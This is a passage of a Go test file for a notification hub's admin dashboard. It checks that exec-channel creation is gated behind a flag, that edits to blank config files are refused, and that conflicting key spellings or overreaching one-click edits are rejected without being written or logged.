		t.Error("channels.toml changed despite a refused edit")
	}
}

func TestAllowExecChannelsOpensThoseEdits(t *testing.T) {
	s, _, chansPath := adminServer(t)
	s.Admin.AllowExec = true

	_, c := etags(t, s)
	rec := adminPost(t, s, "/admin/channels", adminEmail, url.Values{
		"etag": {c}, "id": {"shell"}, "type": {"exec"},
	})
	if rec.Code != http.StatusOK {
		t.Fatalf("create with the flag on: %d — %s", rec.Code, rec.Body.String())
	}

	_, c = etags(t, s)
	rec = adminPost(t, s, "/admin/channels/shell/settings", adminEmail, url.Values{
		"etag": {c}, "confirm": {"1"},
		"body": {"type = \"exec\"\nenabled = false\ncommand = \"/bin/true\"\n"},
	})
	if rec.Code != http.StatusOK {
		t.Fatalf("settings with the flag on: %d — %s", rec.Code, rec.Body.String())
	}
	if !strings.Contains(read(t, chansPath), "/bin/true") {
		t.Error("the command was not written")
	}
}

// The line the flag draws is "choosing what runs", not "touching an exec
// channel at all". Pausing a misfiring one from the browser is worth keeping —
// it acts on a command the operator already chose.
func TestExecChannelCanStillBePausedWithoutTheFlag(t *testing.T) {
	s, _, chansPath := adminServer(t)
	addExecChannel(t, chansPath)
	_, c := etags(t, s)

	rec := adminPost(t, s, "/admin/channels/shell/toggle", adminEmail, url.Values{
		"etag": {c}, "enable": {"0"},
	})
	if rec.Code != http.StatusOK {
		t.Fatalf("pausing an exec channel was refused: %d — %s", rec.Code, rec.Body.String())
	}
	if !strings.Contains(read(t, chansPath), "enabled = false") {
		t.Error("the channel was not parked")
	}
}

// Cosmetic, but the form should not offer what the handler will refuse.
func TestCreateFormOmitsExecWithoutTheFlag(t *testing.T) {
	s, _, _ := adminServer(t)
	if body := adminGet(t, s, "/admin", adminEmail).Body.String(); strings.Contains(body, `value="exec"`) {
		t.Error("the create form offers exec while the flag is off")
	}
	s.Admin.AllowExec = true
	if body := adminGet(t, s, "/admin", adminEmail).Body.String(); !strings.Contains(body, `value="exec"`) {
		t.Error("the create form hides exec even with the flag on")
	}
}

// What the deletes leave on disk is up to the editor, and may be nothing at all.
// The store refuses a blank file from anyone but the dashboard, so this has to
// go through both.
func TestDeletingTheLastEntryGoesLive(t *testing.T) {
	s, keysPath, chansPath := adminServer(t)
	for path, src := range map[string]string{
		keysPath:  "[dev]\nkey = \"nh_test_key_0123456789\"\nchannels = [\"ntfy\"]\n",
		chansPath: "[ntfy]\ntype = \"ntfy\"\nserver = \"http://127.0.0.1:1\"\ntopic = \"tst\"\n",
	} {
		if err := os.WriteFile(path, []byte(src), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	store, err := config.NewStore(&config.Config{KeysFile: keysPath, ChannelsFile: chansPath})
	if err != nil {
		t.Fatal(err)
	}
	s.Store = store
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	go store.Watch(ctx, time.Hour) // so only the save itself can load the file

	k, c := etags(t, s)
	for path, etag := range map[string]string{"/admin/callers/dev/delete": k, "/admin/channels/ntfy/delete": c} {
		if rec := adminPost(t, s, path, adminEmail, url.Values{"etag": {etag}, "confirm": {"1"}}); rec.Code != http.StatusOK {
			t.Fatalf("%s: %d %s", path, rec.Code, rec.Body.String())
		}
	}
	deadline := time.Now().Add(5 * time.Second)
	for len(store.Keyring().Callers()) > 0 || len(store.Channels().IDs()) > 0 {
		if time.Now().After(deadline) {
			t.Fatalf("still live: %d callers, channels %v (keys.toml %q, channels.toml %q)",
				len(store.Keyring().Callers()), store.Channels().IDs(), read(t, keysPath), read(t, chansPath))
		}
		time.Sleep(time.Millisecond)
	}
}

// The store goes on serving the old set while a file is blank, but a blank file
// parses, so an edit used to be spliced into nothing and loaded at once: every
// entry but the new one removed, by an operator who was shown an empty list.
func TestBlankFileCannotBeEditedWhileTheHubIsStillUsingIt(t *testing.T) {
	const banner = "is blank on disk"
	for name, tc := range map[string]struct {
		blank  func(keys, chans string) string
		create string
		form   url.Values
	}{
		"channels": {func(_, chans string) string { return chans }, "/admin/channels", url.Values{"id": {"phone"}, "type": {"ntfy"}}},
		"callers":  {func(keys, _ string) string { return keys }, "/admin/callers", url.Values{"id": {"cron"}}},
	} {
		t.Run(name, func(t *testing.T) {
			s, keysPath, chansPath := adminServer(t)
			path := tc.blank(keysPath, chansPath)
			if err := os.WriteFile(path, []byte("\n"), 0o600); err != nil {
				t.Fatal(err)
			}

			if n := strings.Count(adminGet(t, s, "/admin", adminEmail).Body.String(), banner); n != 1 {
				t.Errorf("the page says the file is blank %d times, want once", n)
			}
			k, c := etags(t, s)
			tc.form.Set("etag", k)
			if path == chansPath {
				tc.form.Set("etag", c)
			}
			rec := adminPost(t, s, tc.create, adminEmail, tc.form)
			if rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), banner) {
				t.Errorf("create on a blank file = %d, want a 400 that says why", rec.Code)
			}
			if got := read(t, path); got != "\n" {
				t.Errorf("the refused edit was written:\n%s", got)
			}
		})
	}
}

func TestFreshInstallCreatesItsFirstEntries(t *testing.T) {
	s, keysPath, chansPath := adminServer(t)
	for _, path := range []string{keysPath, chansPath} {
		if err := os.WriteFile(path, nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	store, err := config.NewStore(&config.Config{KeysFile: keysPath, ChannelsFile: chansPath})
	if err != nil {
		t.Fatal(err)
	}
	s.Store = store

	if strings.Contains(adminGet(t, s, "/admin", adminEmail).Body.String(), "is blank on disk") {
		t.Error("a hub with nothing configured was told its files need restoring")
	}
	k, c := etags(t, s)
	for path, form := range map[string]url.Values{
		"/admin/channels": {"etag": {c}, "id": {"phone"}, "type": {"ntfy"}},
		"/admin/callers":  {"etag": {k}, "id": {"cron"}},
	} {
		if rec := adminPost(t, s, path, adminEmail, form); rec.Code != http.StatusOK {
			t.Errorf("%s: %d %s", path, rec.Code, rec.Body.String())
		}
	}
}

// The page that answers the delete is rendered before the watcher has loaded it,
// so the file is blank and the set is not, exactly as after a truncation.
func TestDeletingTheLastEntryIsNotMistakenForABlankFile(t *testing.T) {
	s, keysPath, _ := adminServer(t)
	if err := os.WriteFile(keysPath, []byte("[dev]\nkey = \"nh_test_key_0123456789\"\nchannels = []\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	k, _ := etags(t, s)
	rec := adminPost(t, s, "/admin/callers/dev/delete", adminEmail, url.Values{"etag": {k}, "confirm": {"1"}})
	if rec.Code != http.StatusOK || strings.TrimSpace(read(t, keysPath)) != "" {
		t.Fatalf("delete: %d, leaving %q", rec.Code, read(t, keysPath))
	}
	if strings.Contains(rec.Body.String(), "is blank on disk") {
		t.Error("the dashboard's own delete was reported as a damaged file")
	}
	k, _ = etags(t, s)
	if rec := adminPost(t, s, "/admin/callers", adminEmail, url.Values{"etag": {k}, "id": {"next"}}); rec.Code != http.StatusOK {
		t.Errorf("creating a caller straight after: %d %s", rec.Code, rec.Body.String())
	}
}

func TestDeleteConfirmationSaysWhatHappensToTheBacklog(t *testing.T) {
	s, _, chansPath := adminServer(t)
	const gone, kept = "anything still queued for it is gone", "its spool is kept"
	ask := func() string {
		return deleteChannel(t, s, "ntfy").Body.String()
	}
	if body := ask(); !strings.Contains(body, kept) || strings.Contains(body, gone) {
		t.Error("deleting the only channel keeps its backlog, but the confirmation does not say so")
	}
	if err := os.WriteFile(chansPath, []byte(read(t, chansPath)+"\n[other]\ntype = \"ntfy\"\nenabled = false\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if body := ask(); !strings.Contains(body, gone) || strings.Contains(body, kept) {
		t.Error("deleting one channel of two drops its backlog, but the confirmation does not say so")
	}
}

// A block has one type or it is not saved. Repeated because the decoder walks a
// table in random order, so a single refusal proves nothing.
func TestSettingsWithTwoSpellingsOfTypeAreRefused(t *testing.T) {
	s, _, chansPath := adminServer(t)
	_, c := etags(t, s)
	adminPost(t, s, "/admin/channels", adminEmail, url.Values{"etag": {c}, "id": {"x"}, "type": {"ntfy"}})
	before := read(t, chansPath)
	_, c = etags(t, s)

	for i := range 200 {
		rec := adminPost(t, s, "/admin/channels/x/settings", adminEmail, url.Values{
			"etag": {c}, "confirm": {"1"},
			"body": {"type = \"ntfy\"\nType = \"smtp\"\nenabled = false\n"},
		})
		if rec.Code == http.StatusOK || read(t, chansPath) != before {
			t.Fatalf("try %d saved a block with two types:\n%s", i, read(t, chansPath))
		}
		if i == 0 && !strings.Contains(html.UnescapeString(rec.Body.String()), `channel "x" sets both "Type" and "type"`) {
			t.Errorf("the refusal does not name the two settings: %s", rec.Body.String())
		}
	}
}

// The dashboard writes its own lower-case spelling, so against a hand-written
// capitalised one it has to refuse, say what to fix, and leave the file and the
// audit log alone.
func TestEditsRefuseToAddASecondSpelling(t *testing.T) {
	const old, cur = "nh_oldkey_aaaa_0123456789", "nh_newkey_zzzz_0123456789"
	const keys = "[dev]\nKey = [\"" + old + "\", \"" + cur + "\"]\nChannels = [\"ntfy\"]\n"
	const chans = "[ntfy]\ntype = \"ntfy\"\ntopic = \"t\"\nEnabled = true\n"

	for _, tc := range []struct {
		name, path, want string
		form             url.Values
	}{
		{"revoke", "/admin/callers/dev/revoke", `caller "dev" sets both "Key" and "key"`,
			url.Values{"prefix": {prefixOf(old)}, "confirm": {"1"}}},
		{"rotate", "/admin/callers/dev/rotate", `caller "dev" sets both "Key" and "key"`, url.Values{}},
		{"grants", "/admin/callers/dev/grants", `caller "dev" sets both "Channels" and "channels"`, url.Values{}},
		{"toggle", "/admin/channels/ntfy/toggle", `channel "ntfy" sets both "Enabled" and "enabled"`,
			url.Values{"enable": {"0"}}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, keysPath, chansPath := adminServer(t)
			for path, src := range map[string]string{keysPath: keys, chansPath: chans} {
				if err := os.WriteFile(path, []byte(src), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			k, c := etags(t, s)
			tc.form.Set("etag", k)
			if strings.HasPrefix(tc.path, "/admin/channels/") {
				tc.form.Set("etag", c)
			}

			rec := adminPost(t, s, tc.path, adminEmail, tc.form)
			page := html.UnescapeString(rec.Body.String())
			if rec.Code != http.StatusBadRequest {
				t.Errorf("status = %d, want 400", rec.Code)
			}
			if !strings.Contains(page, tc.want) || !strings.Contains(page, "lower case") {
				t.Errorf("the refusal does not say what to fix: %s", page)
			}
			if strings.Contains(page, old) || strings.Contains(page, cur) {
				t.Error("the refusal shows a live key")
			}
			if read(t, keysPath) != keys || read(t, chansPath) != chans {
				t.Error("a refused edit was written")
			}
			if log := readLog(t, keysPath); len(log) != 0 {
				t.Errorf("a refused edit was logged as done: %v", log)
			}
		})
	}
}

// The setting a one-click edit names is the only thing it changes, whatever text
// the block's other settings hold.
func TestOneClickEditsChangeOnlyTheirSetting(t *testing.T) {
	const note = "note = [\"\"\"say \"hi\"\"\"\", \"\"\"\n]\nenabled = maybe\n\"\"\"]\n"
	s, _, chansPath := adminServer(t)
	before := "[x]\ntype = \"ntfy\"\n" + note + "enabled = false\ntopic = \"t\"\n"
	if err := os.WriteFile(chansPath, []byte(before), 0o600); err != nil {
		t.Fatal(err)
	}
	_, c := etags(t, s)
	rec := adminPost(t, s, "/admin/channels/x/toggle", adminEmail, url.Values{"etag": {c}, "enable": {"0"}})
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d", rec.Code)
	}
	if got := read(t, chansPath); got != before {
		t.Errorf("disabling a disabled channel rewrote it:\n%s", got)
	}
}

// The editor does not read a header whose first part is quoted, so it takes a
// caller's defaults for the caller's own settings. The parser knows better, and
// the operator has to hear that this edit is one to make by hand.
func TestOneClickEditThatWouldChangeMoreIsRefused(t *testing.T) {
	const old, cur = "nh_oldkey_aaaa_0123456789", "nh_newkey_zzzz_0123456789"
	for _, tc := range []struct {
		action, src string
		form        url.Values
	}{
		{"grants", "[dev]\nkey = \"" + old + "\"\nChannels = []\n[\"dev\".defaults]\nchannels = \"q\"\n",
			url.Values{"channel": {"ntfy"}}},
		{"rotate", "[dev]\nKey = [\"" + old + "\", \"" + cur + "\"]\nchannels = []\n[\"dev\".defaults]\nkey = \"q\"\n",
			url.Values{}},
		{"revoke", "[dev]\nKey = [\"" + old + "\", \"" + cur + "\"]\nchannels = []\n[\"dev\".defaults]\nkey = \"q\"\n",
			url.Values{"prefix": {prefixOf(old)}, "confirm": {"1"}}},
	} {
		t.Run(tc.action, func(t *testing.T) {
			s, keysPath, _ := adminServer(t)
			if err := os.WriteFile(keysPath, []byte(tc.src), 0o600); err != nil {
				t.Fatal(err)
			}
			k, _ := etags(t, s)
			tc.form.Set("etag", k)
			rec := adminPost(t, s, "/admin/callers/dev/"+tc.action, adminEmail, tc.form)
			if rec.Code != http.StatusBadRequest {
				t.Errorf("status = %d, want 400", rec.Code)
			}
			if page := html.UnescapeString(rec.Body.String()); !strings.Contains(page, "edit the file by hand") {
				t.Errorf("the refusal does not say what to do instead: %s", page)
			}
			if got := read(t, keysPath); got != tc.src {
				t.Errorf("a refused edit was written:\n%s", got)
			}
			if log := readLog(t, keysPath); len(log) != 0 {
				t.Errorf("a refused edit was logged as done: %v", log)
			}
		})
	}
}
